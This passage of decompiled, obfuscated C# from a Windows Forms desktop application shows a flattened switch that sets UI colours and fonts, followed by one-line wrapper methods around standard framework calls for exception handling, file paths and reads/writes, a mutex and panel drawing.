					_FC = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(2011033789));
					_XB = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1557073570));
					num = -1128629065;
					continue;
				case 31u:
					_7d = ColorTranslator.FromHtml(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1635409841));
					_K = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1073031297));
					num = -827132626;
					continue;
				case 10u:
					_4H = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1608391044));
					num = -1369617876;
					continue;
				case 0u:
					array[5] = new _jF(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-28950774), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1575112091), true, _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(2142359849), _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1914182169), _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-799319272), _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(101499669), _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1955122696), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1573704927), _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1977258437), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1537603006), _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-740877779));
					num = -2069019934;
					continue;
				case 30u:
					array[4] = new _jF(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1593305171), _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-760161302), true, _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(113407069), _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1621957516), _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1708259648), _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1426184854), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(802645499), _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(2019529712), _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-629852132), _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(185504333), _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-578998153));
					num = -1995797363;
					continue;
				case 23u:
					_bC = Color.FromArgb(16, 92, 74, 50);
					num = ((int)num2 * -978897084) ^ 0x6AF480B9;
					continue;
				case 38u:
					_2e = Color.FromArgb(26, 0, 0, 0);
					num = ((int)num2 * -731177329) ^ -1828328708;
					continue;
				case 36u:
					_YE = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1666300684));
					num = -1639720249;
					continue;
				case 29u:
					_Kf = ColorTranslator.FromHtml(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(744170461));
					num = -1753098910;
					continue;
				case 39u:
					_Di = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(339860118));
					_qD = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-483102255));
					_P = ColorTranslator.FromHtml(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-212540646));
					_qL = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1888387762));
					_Ig = ColorTranslator.FromHtml(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1271223149));
					_Bh = ColorTranslator.FromHtml(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1616209550));
					_hd = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1864745907));
					_yf = ColorTranslator.FromHtml(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1852447994));
					_GL = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-2055585297));
					_zC = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(268512865));
					_BI = Color.FromArgb(28, 62, 55, 45);
					_Pg = ColorTranslator.FromHtml(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1885128358));
					_ZK = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1672472532));
					num = -747973418;
					continue;
				case 9u:
					_FM = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1573401108));
					num = -1693766547;
					continue;
				case 13u:
					_Hj = ColorTranslator.FromHtml(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1153851836));
					_LH = Color.FromArgb(190, 255, 255, 255);
					num = -1758449948;
					continue;
				case 34u:
					_sc = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-857116067));
					num = -1655467724;
					continue;
				case 25u:
					_jI = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1619628595));
					_Aj = Color.FromArgb(17, 90, 74, 42);
					num = -2108135370;
					continue;
				case 35u:
					_UB = Color.FromArgb(24, 60, 50, 38);
					num = ((int)num2 * -1822898602) ^ -456506326;
					continue;
				case 3u:
					_QC = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1744618995));
					_Ej = ColorTranslator.FromHtml(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(260503246));
					_gg = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1765693733));
					num = -485739950;
					continue;
				case 24u:
					_ae = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1854307043));
					num = -1109218168;
					continue;
				case 18u:
					_Yg = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), 8.5f);
					num = -1128603138;
					continue;
				case 4u:
					return;
				}
				break;
			}
		}
	}

	static void _206D_200C_206C_202D_206A_202D_206D_206F_200E_202D_202D_206B_206D_200B_206E_200D_206B_206F_202C_206F_202A_206A_206E_202C_200F_206E_206E_202B_206C_206A_206F_200E_202C_206D_200E_206A_202E_202B_202B_202E_202E(UnhandledExceptionMode P_0)
	{
		Application.SetUnhandledExceptionMode(P_0);
	}

	static void _206A_206C_206C_202E_206C_206A_200F_206F_206D_206C_206C_200D_200D_206F_200B_206E_206F_200E_206D_206A_200D_200E_200B_202E_202E_206E_206F_200B_202E_206C_206C_206F_200D_202D_202C_200E_202C_202E_200E_200C_202E(ThreadExceptionEventHandler P_0)
	{
		Application.ThreadException += P_0;
	}

	static AppDomain _206C_206F_200C_206B_206D_206D_206E_200D_200C_200B_206D_206A_202C_206A_202B_206D_206C_206E_200F_206B_202D_200C_206A_200E_206D_202A_200F_202D_206A_200D_206D_200D_200F_200E_202C_202E_206E_202E_200C_202D_202E()
	{
		return AppDomain.CurrentDomain;
	}

	static void _206F_206A_206F_206E_200D_200B_200E_202C_206F_206A_200C_200E_206C_200B_206D_206A_206D_206E_202C_200C_206E_206A_202C_206A_202C_206A_200D_200F_206D_200E_200C_206F_206B_200D_200F_202D_202D_200F_202E_206F_202E(AppDomain P_0, UnhandledExceptionEventHandler P_1)
	{
		P_0.UnhandledException += P_1;
	}

	static string _206E_202B_202E_206B_206E_202D_200C_202E_206B_206C_206F_200B_202B_200F_200F_202A_206C_206B_202B_200C_202C_200B_200F_206D_202B_202C_200B_200B_200D_206E_206F_206A_206B_202A_200C_202B_202D_200C_206E_202C_202E(Environment.SpecialFolder P_0)
	{
		return Environment.GetFolderPath(P_0);
	}

	static string _200F_206F_206D_200F_206B_200B_206D_202E_206F_202E_200D_202A_200F_206E_202B_206E_202E_200B_200E_206B_202D_206D_206C_202B_206A_202D_206A_206E_202B_206D_200C_206B_206D_206E_202D_200C_206C_206C_206B_200C_202E(string P_0, string P_1, string P_2)
	{
		return Path.Combine(P_0, P_1, P_2);
	}

	static string _206F_200F_200E_206B_206C_200D_206B_206C_206B_200D_202A_202A_202C_206A_200C_202D_202C_200C_200D_200B_206F_206D_202D_202E_206B_206C_206C_200D_206D_202D_206E_206E_200B_206E_206A_202C_206C_202C_202E_200D_202E(string P_0, string P_1)
	{
		return Path.Combine(P_0, P_1);
	}

	static string _206C_206C_200C_200E_206B_202D_202C_200B_200F_202E_206B_206C_206E_202B_206C_206A_200C_200F_202D_200C_206E_206F_202A_200B_206F_200B_206F_200C_202A_202A_202A_200F_206F_206B_200B_202E_200E_206B_202C_206C_202E(string P_0)
	{
		return Path.GetDirectoryName(P_0);
	}

	static bool _200F_206E_206F_206D_200F_206E_200C_200C_202A_202D_206E_202B_202B_202E_200D_200F_202C_206F_206A_200C_200D_206A_206C_200D_200F_206A_200F_200E_206B_206E_206C_200E_202C_202C_206C_202C_202A_202C_200F_206F_202E(string P_0)
	{
		return string.IsNullOrEmpty(P_0);
	}

	static DirectoryInfo _202A_202A_200D_206B_206D_206B_200D_206B_202D_206A_200C_202B_206C_200C_200C_202D_200D_200E_202E_206E_202A_206A_206B_206A_202D_206E_206B_206C_206C_202A_200E_206C_206B_206F_206B_200B_200B_206E_202A_202D_202E(string P_0)
	{
		return Directory.CreateDirectory(P_0);
	}

	static StringBuilder _206F_200C_206E_200D_206E_202C_200F_202C_202C_200C_200E_202C_200B_206F_202C_200D_200B_206F_206B_206E_206F_200B_206E_206A_200D_202D_200E_200F_202E_206C_200C_200E_202D_202B_206A_206A_200F_202D_206D_200F_202E()
	{
		return new StringBuilder();
	}

	static string _200D_200D_200C_206D_206A_206A_206A_206B_206D_202D_206C_206A_200F_206A_206B_200E_206E_206D_202C_202A_200C_202C_202B_206B_202C_200F_200E_200D_206E_200B_202A_206B_200B_200C_206F_202E_206D_200D_206B_202D_202E(string P_0, string P_1, string P_2)
	{
		return P_0 + P_1 + P_2;
	}

	static StringBuilder _206B_206E_206E_200C_206A_202C_202B_200B_206F_202D_200B_206B_200D_202D_200F_200D_202C_200B_200C_202D_200F_202B_200F_202D_200C_206C_200F_206F_200B_206B_206B_206B_200E_202B_200B_206D_202E_200D_206D_202A_202E(StringBuilder P_0, string P_1)
	{
		return P_0.AppendLine(P_1);
	}

	static string _202B_202D_206E_200F_202D_200E_200E_202C_206A_202E_202E_202E_202C_202E_206D_202E_202C_200B_202E_206B_202B_206C_206C_200F_202C_206D_202B_200E_202B_206F_206B_200B_206D_202C_200F_202E_202E_206C_202A_200F_202E(object P_0)
	{
		return P_0.ToString();
	}

	static StringBuilder _206A_206A_202E_200C_202A_202B_200D_206F_206C_202B_200D_206B_200F_200E_200B_206D_202D_202E_206C_200E_206C_202D_202D_202A_200F_200D_202D_202E_202C_206C_206A_206B_200F_202D_202E_200B_206E_206F_206A_206D_202E(StringBuilder P_0)
	{
		return P_0.AppendLine();
	}

	static UTF8Encoding _206D_206B_202E_200F_206B_202C_206B_206F_202B_200C_206F_200F_200F_206E_202C_206D_206D_200D_200B_202D_202D_206C_200B_206D_202B_206C_206B_206C_206F_202A_200C_200B_206C_200B_206A_200D_206B_202E_200D_206A_202E(bool P_0)
	{
		return new UTF8Encoding(P_0);
	}

	static void _202C_202C_206B_206F_202E_200C_206E_206F_202E_200D_206C_206F_202C_206D_206C_202E_206E_206B_206C_200B_206C_202B_206E_206E_202E_202B_200B_200C_202C_206D_200C_200F_206E_206C_206B_202C_206B_200E_202C_200E_202E(string P_0, string P_1, Encoding P_2)
	{
		File.AppendAllText(P_0, P_1, P_2);
	}

	static int _202C_206D_202C_202E_200C_206F_202A_202D_202B_202D_202C_200E_206E_206C_200C_202E_202C_206F_200B_202D_200F_202D_202C_206A_206E_200C_200B_200D_206E_200C_206C_206E_200F_202A_200E_206D_206F_202B_206D_202B_202E(ref int P_0, int P_1)
	{
		return Interlocked.Exchange(ref P_0, P_1);
	}

	static DialogResult _206E_206B_200E_200F_206A_206A_206F_202A_200F_202A_202C_200C_200D_200D_200C_200F_206F_206A_206C_206D_202A_202E_200B_200B_206D_202E_206A_200D_202C_200F_206B_200B_206D_200C_202E_206A_202A_200C_206A_202C_202E(string P_0, string P_1, MessageBoxButtons P_2, MessageBoxIcon P_3)
	{
		return MessageBox.Show(P_0, P_1, P_2, P_3);
	}

	static bool _202D_206A_206F_202C_206D_202D_202E_206A_200C_200F_200B_202C_206D_202D_200B_200C_200D_206C_206D_206E_202B_206B_206D_200C_200C_202D_206D_200B_206F_202B_202C_200B_206D_200F_202C_206E_202B_202A_200C_206A_202E(string P_0, string P_1)
	{
		return P_0 == P_1;
	}

	static string _200B_202A_202D_206E_202D_206B_206F_200E_206B_200E_206F_206A_200E_202D_206F_206B_206A_206B_202B_206D_206D_206E_200D_206A_200D_206F_200B_202A_200C_200E_206B_200E_206B_206E_200C_200D_202D_206C_200E_206D_202E()
	{
		return Application.ExecutablePath;
	}

	static bool _200E_200B_202D_200E_206C_202E_206F_202C_202C_200C_202E_200C_202E_206C_202B_202B_200E_206D_200F_202D_206C_202B_200D_202D_200C_202B_202D_206A_206D_202B_206C_202E_206C_202A_202A_206E_200E_200F_200B_206B_202E(string P_0)
	{
		return File.Exists(P_0);
	}

	static DateTime _200F_202A_200C_200E_202A_202B_200D_202A_206E_206E_200E_202C_206B_206B_200E_200B_206E_206E_200B_206E_202E_202D_200C_202C_206C_200C_202E_206A_202E_200E_206E_202D_200C_200F_200D_206F_200B_200F_200B_200E_202E(string P_0)
	{
		return File.GetLastWriteTime(P_0);
	}

	static string[] _206B_206E_200E_202A_202B_200D_200F_200F_200F_200D_206D_206C_200E_206E_206F_206A_202A_200C_206E_200C_200E_202D_202D_200D_206C_202A_206E_206F_206E_202C_206E_202E_206F_202B_200E_206F_200B_200F_200D_206D_202E(string P_0)
	{
		return File.ReadAllLines(P_0);
	}

	static int _202B_206B_206B_206F_206E_200B_206B_200B_202C_206C_206A_202E_202D_200B_206C_200F_200C_206F_200D_200C_202B_206C_206C_206B_202B_202C_202B_206E_200B_200D_206E_206D_202C_206C_206F_206A_200B_200D_206D_200C_202E(string P_0, char P_1)
	{
		return P_0.IndexOf(P_1);
	}

	static string _206E_206C_202E_202D_202C_206F_206E_202D_202E_206D_206D_200B_206C_202E_202D_200E_200F_202E_206F_206A_200C_206C_202E_202C_202B_206D_200B_202B_202A_202D_206A_202C_202C_202D_206B_202C_200B_206B_200D_200F_202E(string P_0, int P_1, int P_2)
	{
		return P_0.Substring(P_1, P_2);
	}

	static string _202B_200F_202C_200B_202A_206B_200E_200D_206B_202E_206C_200E_200C_200D_206E_200C_200D_202D_200B_200C_206F_202E_206D_202A_206A_206C_200B_200F_206D_200E_200B_200C_206D_206A_200D_206F_200E_206A_206C_200F_202E(string P_0)
	{
		return P_0.Trim();
	}

	static string _206D_206A_202A_202C_200C_202B_202C_206C_202C_200F_202C_206F_200F_200E_202E_202E_200C_202C_206A_200C_202E_202A_200F_206F_200D_206A_200B_200E_202B_202C_202A_200F_202C_200D_200E_200E_206C_202C_202E_200F_202E(string P_0, int P_1)
	{
		return P_0.Substring(P_1);
	}

	static Color _200F_206A_202B_202D_206C_206F_202E_206E_206D_202E_200D_202B_202B_200B_206A_206C_200B_200C_202E_206F_206D_206F_206F_200D_206D_200D_206B_206C_202D_202E_200E_206B_200C_202E_206D_202B_200E_200B_206D_202B_202E(string P_0)
	{
		return ColorTranslator.FromHtml(P_0);
	}

	static string _202E_206E_202E_202E_202E_200D_202C_200E_200F_206B_200C_200F_206B_200C_206C_202B_202C_202C_206F_200E_206A_206B_200F_206A_206A_202D_202A_206A_206C_200B_200C_200F_202A_200B_206D_200D_206B_200E_202D_200C_202E(Color P_0)
	{
		return ColorTranslator.ToHtml(P_0);
	}

	static string _206A_202A_200C_206E_200E_206A_206C_200D_202B_200D_206B_206C_200F_202B_206F_200F_200F_202A_200D_202B_200B_206C_202C_200D_206C_200B_200E_200E_206E_200B_202B_200D_200F_206B_202D_206A_202B_206D_206C_202C_202E(string P_0, string P_1)
	{
		return P_0 + P_1;
	}

	static void _206A_200B_202B_206A_206D_200F_206F_206D_200D_206D_200F_200B_206C_202D_200D_206F_206B_206D_200E_200D_206E_200B_200E_200D_200C_202A_202D_206F_202A_202D_202D_206E_200B_202A_206B_206E_206D_206F_200E_202E_202E(string P_0, string[] P_1, Encoding P_2)
	{
		File.WriteAllLines(P_0, P_1, P_2);
	}

	static string _202A_202C_200C_200E_202A_206A_200B_206D_206F_200C_200B_202D_206C_200F_200D_202E_206C_200C_206F_200C_206D_206C_202A_200C_200C_206A_200C_206C_200C_200C_200E_200B_206C_202C_200D_206A_200D_206B_200F_200C_202E(Exception P_0)
	{
		return P_0.Message;
	}

	static Mutex _206B_202A_202D_206E_202D_206A_202A_206F_200B_206D_200C_206F_202B_202D_202B_206A_206C_200E_206A_200D_206C_200D_206C_200F_206A_202D_206C_206B_202A_200B_200E_206D_200B_200B_206F_206A_202A_200C_206E_200C_202E(bool P_0, string P_1, ref bool P_2)
	{
		return new Mutex(P_0, P_1, out P_2);
	}

	static GraphicsPath _200C_206E_202B_206E_206D_200B_206C_206B_200C_202D_206D_206E_202C_200C_202B_206E_200C_200E_206A_206F_206D_200E_202D_202C_202E_206E_200F_206D_202D_200B_200D_206C_206F_206F_200F_206C_206E_206D_202A_206F_202E()
	{
		return new GraphicsPath();
	}

	static void _200F_206E_202B_202A_200B_206C_206A_202A_202E_200B_200D_200D_200D_206D_206B_202E_206A_202A_200F_202A_202D_206D_200B_200D_202C_200D_206A_206A_206C_202A_206E_206D_202A_206E_202D_200B_206A_206D_206E_206E_202E(GraphicsPath P_0, int P_1, int P_2, int P_3, int P_4, float P_5, float P_6)
	{
		P_0.AddArc(P_1, P_2, P_3, P_4, P_5, P_6);
	}

	static void _200B_200C_202C_202A_202C_200D_206E_206F_206C_206D_200E_202D_200C_200F_202C_200E_200D_206F_206E_202E_202E_206C_206D_200F_202C_206C_202E_206D_206E_206C_206C_200E_206C_206E_200F_200D_200B_202C_202A_206D_202E(GraphicsPath P_0)
	{
		P_0.CloseAllFigures();
	}

	static Panel _206D_202D_206D_206B_202A_206F_206A_206A_200E_202D_200E_206B_200E_206D_200C_200D_202A_200F_200F_206E_206F_202A_200D_206F_202C_200B_202D_202B_206F_206E_200D_202A_206E_202A_206B_206A_206A_202A_206D_202E_202E()
	{
		return new Panel();
	}

	static void _206D_206D_202C_200F_206E_200D_206E_200E_202B_202D_206C_200D_206B_206E_202D_206C_202C_206B_206C_202B_202C_202B_200D_200D_206B_202B_200F_206C_206D_200B_200D_206E_202A_206E_202A_206C_202D_202C_202B_200C_202E(Control P_0, Point P_1)
	{
		P_0.Location = P_1;
	}

	static void _202D_206F_202A_202B_206A_200C_206C_202D_202C_200D_206C_206B_200F_200C_200B_206A_202B_200B_202D_200B_206B_206E_206C_206F_202E_200C_202D_202A_200F_200D_202C_200F_206E_200F_202C_202E_202D_206E_200E_206A_202E(Control P_0, Size P_1)
	{
		P_0.Size = P_1;
	}

	static void _200C_202D_202C_202A_206F_202A_202D_206A_206E_206C_200C_206B_202C_200F_200E_202C_200C_206F_206C_200E_202B_202A_206E_200F_206C_200D_206C_206F_200B_200D_202B_206E_200F_200F_206C_206E_206F_202B_200D_200E_202E(Control P_0, Color P_1)
	{
		P_0.BackColor = P_1;
	}

